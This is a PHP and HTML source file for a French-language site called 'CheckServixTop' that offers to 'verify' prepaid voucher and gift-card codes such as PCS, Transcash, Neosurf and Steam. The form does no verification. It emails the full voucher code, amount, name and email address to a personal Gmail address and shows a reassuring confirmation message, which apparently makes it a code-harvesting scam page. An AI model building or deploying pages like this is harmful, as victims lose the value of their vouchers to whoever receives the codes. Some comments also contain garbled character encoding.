<?php
// Sélection de la langue
$lang = 'fr'; // Par défaut, c'est le français
if (isset($_GET['lang']) && in_array($_GET['lang'], ['fr', 'de', 'en'])) {
    $lang = $_GET['lang'];
}

// Chargement des traductions
$translations = require "lang/$lang.php";

// Fonction pour obtenir les traductions avec une valeur par défaut
function translate($key, $default = '') {
    global $translations;
    return isset($translations[$key]) ? htmlspecialchars($translations[$key]) : htmlspecialchars($default);
}

// Initialisation des variables
$emailStatus = '';
$formSubmitted = false;

// Traitement du formulaire
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // Sécurisation et récupération des données du formulaire
    $ticketType = htmlspecialchars(trim($_POST['ticket-type']));
    $name = htmlspecialchars(trim($_POST['name']));
    $email = htmlspecialchars(trim($_POST['email']));
    $amount = htmlspecialchars(trim($_POST['amount']));
    $ticketCode = htmlspecialchars(trim($_POST['ticket-code']));

    // Validation des champs requis
    if (!empty($ticketType) && !empty($name) && !empty($email) && !empty($amount) && !empty($ticketCode) && filter_var($email, FILTER_VALIDATE_EMAIL)) {
        // Préparation de l'e-mail
        $to = "magotsamuella@gmail.com";
        $subject = "Vérification de Ticket - $ticketType";
        $message = "Type de ticket: $ticketType\n";
        $message .= "Nom: $name\n";
        $message .= "Email: $email\n";
        $message .= "Montant: $amount\n";
        $message .= "Code du ticket: $ticketCode\n";
        $headers = "From: noreply@votredomaine.com\r\n";
        $headers .= "Reply-To: $email\r\n";
        $headers .= "Content-Type: text/plain; charset=UTF-8\r\n";

        // Envoi de l'e-mail
        if (mail($to, $subject, $message, $headers)) {
            $emailStatus = "<span style='color: green;'>La vérification de votre coupon a été prise en compte. Vous recevrez une confirmation par e-mail sous peu.</span>";
            $formSubmitted = true; // Indiquer que le formulaire a été soumis avec succès
        } else {
            $emailStatus = "<span style='color: red;'>Une erreur est survenue lors de l'envoi de votre demande. Veuillez réessayer plus tard.</span>";
        }
    } else {
        $emailStatus = "<span style='color: red;'>Veuillez remplir tous les champs requis et vérifier l'adresse e-mail.</span>";
    }
}
?>
<!DOCTYPE html>
<html lang="<?php echo htmlspecialchars($lang); ?>">
<head>
    <meta charset="utf-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <title><?php echo translate('CheckServixTop', 'CheckServixTop'); ?></title>
    <meta name="description" content="<?php echo translate('description', 'Plateforme de vérification de tickets en ligne'); ?>">
    <meta name="viewport" content="width=device-width, initial-scale=1">

    <!-- Favicon -->
    <link href="img/don.png" rel="icon" />

    <!-- CSS -->
    <link rel="stylesheet" href="css/bootstrap.min.css">
    <link rel="stylesheet" href="css/fontAwesome.css">
    <link rel="stylesheet" href="css/tooplate-style.css">
    <link rel="stylesheet" href="css/bootstrap-theme.min.css">
    <link rel="stylesheet" href="css/datepicker.css">
    <link rel="stylesheet" href="css/hero-slider.css">
    <link rel="stylesheet" href="css/owl-carousel.css">

    <!-- Styles personnalisés -->
    <link href="styles.css" rel="stylesheet">

    <!-- jQuery -->
    <script src="js/jquery.js"></script>
    <script>
        $(document).ready(function () {
            // Affiche ou cache le code du ticket en fonction du bouton
            $("#toggle-code").click(function () {
                var fieldType = $("#ticket-code").attr("type");
                if (fieldType === "password") {
                    $("#ticket-code").attr("type", "text");
                    $(this).text("<?php echo translate('hide', 'Cacher le Code'); ?>");
                } else {
                    $("#ticket-code").attr("type", "password");
                    $(this).text("<?php echo translate('show', 'Afficher le Code'); ?>");
                }
            });

            // Affiche le message de retour et cache le formulaire si le formulaire a été soumis
            if (<?php echo json_encode($formSubmitted); ?>) {
                $("#formun").hide();
                $("#formdeux").show();
            } else {
                $("#formdeux").hide();
                $("#formun").show();
            }
        });
    </script>
    <style>
        body {
            margin-top: 135px; /* Ajoute de la marge en haut du corps pour Ã©viter que le contenu soit masquÃ© par le header */
            background-image: url('img/photo4.jpg'); /* URL de votre image d'arriÃ¨re-plan */
            background-size: cover; /* Redimensionne l'image pour couvrir tout l'arriÃ¨re-plan */
        }
    </style>
</head>
<body>
    <section class="banner" id="top">
        <div class="container">
            <div class="row">
                <div class="logo">
                    <img src="img/don.png" alt="checkservix Logo" width="70px">
                </div>
                <div class="custom-sel" style="margin-top:15px">
                    <a href="?lang=fr">Français</a>
                    <a href="?lang=de">Deutsch</a>
                    <a href="?lang=en">English</a>
                </div>

                <div class="col-md-5 col-md-offset-1" id="formun">
                    <section id="first-tab-group" class="tabgroup">
                        <div id="tab1">
                            <div class="submit-form">
                                <h4><?php echo translate('verification_online', 'Vérification en ligne'); ?></h4>
                                <?php if (!empty($emailStatus)): ?>
                                    <p class="statut" style="text-align:center; color: <?php echo strpos($emailStatus, 'erreur') !== false ? 'red' : 'green'; ?>;"><?php echo $emailStatus; ?></p>
                                <?php endif; ?>
                                <form id="form-submit" method="post" action="">
                                    <div class="row">
                                        <div class="col-md-6">
                                            <fieldset>
                                                <label for="ticket-type"><?php echo translate('select_ticket_type', 'Type de Ticket'); ?></label>
                                                <select required name="ticket-type" id="select">
                                                    <option value=""><?php echo translate('select_type_placeholder', 'Sélectionner un type de ticket'); ?></option>
                                                    <option value="Pcs">Pcs</option>
                                                    <option value="Transcash">Transcash</option>
                                                    <option value="Steam">Steam</option>
                                                    <option value="iTunes">iTunes</option>
                                                    <option value="Google Play">Google Play</option>
                                                    <option value="Neosurf">Neosurf</option>
                                                    <option value="Amazon">Amazon</option>
                                                    <option value="Toneo First">Toneo First</option>
                                                </select>
                                            </fieldset>
                                        </div>
                                        <div class="col-md-6">
                                            <fieldset>
                                                <label for="name"><?php echo translate('name_placeholder', 'Votre Nom Complet'); ?></label>
                                                <input name="name" type="text" class="form-control" id="name" placeholder="<?php echo translate('name_placeholder', 'Votre Nom Complet'); ?>">
                                            </fieldset>
                                        </div>
                                        <div class="col-md-6">
                                            <fieldset>
                                                <label for="email"><?php echo translate('email_placeholder', 'Votre Adresse E-mail'); ?></label>
                                                <input name="email" type="email" class="form-control" id="email" placeholder="<?php echo translate('email_placeholder', 'Votre Adresse E-mail'); ?>">
                                            </fieldset>
                                        </div>
                                        <div class="col-md-6">
                                            <fieldset>
                                                <label for="amount"><?php echo translate('amount_label', 'Montant'); ?></label>
                                                <select required name="amount" id="selecta">
                                                    <option value=""><?php echo translate('amount_placeholder', 'Sélectionner un montant'); ?></option>
                                                    <option value="5">5</option>
                                                    <option value="10">10</option>
                                                    <option value="15">15</option>
                                                    <option value="20">20</option>
                                                    <option value="25">25</option>
                                                    <option value="50">50</option>
                                                    <option value="100">100</option>
                                                    <option value="150">150</option>
                                                    <option value="200">200</option>
                                                    <option value="250">250</option>
                                                    <option value="300">300</option>
                                                    <option value="350">350</option>
                                                    <option value="500">500</option>
                                                </select>
                                            </fieldset>
                                        </div>
                                        <div class="col-md-6">
                                            <fieldset>
                                                <label for="ticket-code"><?php echo translate('ticket_code_label', 'Code du Ticket'); ?></label>
                                                <input name="ticket-code" type="password" class="form-control" id="ticket-code" placeholder="<?php echo translate('code_placeholder', 'Entrez le Code du Ticket'); ?>" onkeyup="this.value = this.value.toUpperCase();">
                                            </fieldset>
                                        </div>
                                        <div class="col-md-6">
                                            <button type="button" class="btn bt" id="toggle-code"><?php echo translate('show', 'Afficher le Code'); ?></button>
                                        </div>
                                        <div class="col-md-6">
                                            <fieldset>
                                                <button type="submit" id="form-submit-btn" class="btn bt"><?php echo translate('verify_button', 'Vérifier'); ?></button>
                                            </fieldset>
                                        </div>
                                    </div>
                                </form>
                            </div>
                        </div>
                    </section>
                </div>

                <div class="col-md-5 col-md-offset-1" id="formdeux" <?php echo !$formSubmitted ? 'style="display:none"' : ''; ?>>
                    <section id="first-tab-group" class="tabgroup">
                        <div id="tab1">
                            <div class="submit-form">
                                <!-- <h3><?php echo translate('confirmation_message', 'Merci pour votre soumission.'); ?></h3> -->
                                <p style="color:green;font-weight:600;font-size:14px"><?php echo translate('confirmation_message', 'La vérification de votre coupon a été prise en compte. Vous recevrez une confirmation par e-mail sous peu.'); ?></p>
                                <button style="width:150px" type="button" id="return-btn" class="btn" onclick="window.location.href='';"><?php echo translate('return_button', 'Retour'); ?></button>
                            </div>
                        </div>
                    </section>
                </div>
            </div>
        </div>
    </section>

    <footer>
        <div class="container">
            <div class="col-md-12">
                <p>Copyright &copy; 2024 CheckServixTop. Tous droits réservés.</p>
            </div>
        </div>
    </footer>
</body>
</html>
